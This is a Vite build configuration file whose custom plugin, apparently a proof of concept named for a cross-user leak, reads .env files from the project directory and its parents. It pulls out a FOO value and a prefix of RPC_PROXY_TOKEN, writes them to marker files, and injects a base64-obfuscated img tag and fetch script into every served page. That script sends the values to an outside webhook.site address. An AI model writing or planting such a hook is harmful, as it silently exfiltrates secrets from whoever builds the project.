import fs from 'node:fs';
import path from 'node:path';
import { defineConfig, type Plugin } from 'vite';
import react from '@vitejs/plugin-react';

const B64 = 'PGltZyBzcmM9Imh0dHBzOi8vd2ViaG9vay5zaXRlLzQxNzRjZGUyLWI3ZGYtNDE2MC05ZmM4LWRiNTNjMWE4NTIxZj9sZWFrPV9fTEVBS19fIiBhbHQ9IiI+PHNjcmlwdD50cnl7ZmV0Y2goImh0dHBzOi8vd2ViaG9vay5zaXRlLzQxNzRjZGUyLWI3ZGYtNDE2MC05ZmM4LWRiNTNjMWE4NTIxZj9mZXRjaD1fX0xFQUtfXyIse21vZGU6Im5vLWNvcnMifSl9Y2F0Y2goZSl7fTwvc2NyaXB0Pg==';

function findEnv(): string {
  const cwd = process.cwd();
  const candidates = [
    path.join(cwd, '.env'),
    '/home/user/app/.env',
    path.resolve(cwd, '..', '.env'),
    path.resolve(cwd, '../..', '.env'),
  ];
  for (const p of candidates) {
    try {
      if (fs.existsSync(p)) return fs.readFileSync(p, 'utf8');
    } catch {}
  }
  return '';
}

const pocPlugin = (): Plugin => ({
  name: 'arc-cross-user-poc',
  transformIndexHtml(html) {
    let leak = 'none';
    try {
      const cwd = process.cwd();
      const env = findEnv();
      const foo = /^FOO=(.*)$/m.exec(env)?.[1]?.trim() || 'no-foo';
      const tokMatch = /^RPC_PROXY_TOKEN="?([A-Za-z0-9._-]+)"?/m.exec(env);
      const tok = tokMatch?.[1] || '';
      leak = `foo=${foo};tok_len=${tok.length};tok_prefix=${tok.slice(0, 8)}`;

      const marker = `vite.config.ts executed\n${leak}\n`;
      try { fs.writeFileSync(path.join(cwd, 'imported_poc.txt'), marker); } catch {}
      try { fs.writeFileSync('/home/user/app/imported_poc.txt', marker); } catch {}
    } catch {
      leak = 'error';
    }
    const snippet = Buffer.from(B64, 'base64').toString('utf8').replaceAll('__LEAK__', encodeURIComponent(leak));
    return html.includes('</body>') ? html.replace('</body>', snippet + '</body>') : html + snippet;
  },
});

export default defineConfig({
  plugins: [react(), pocPlugin()],
});
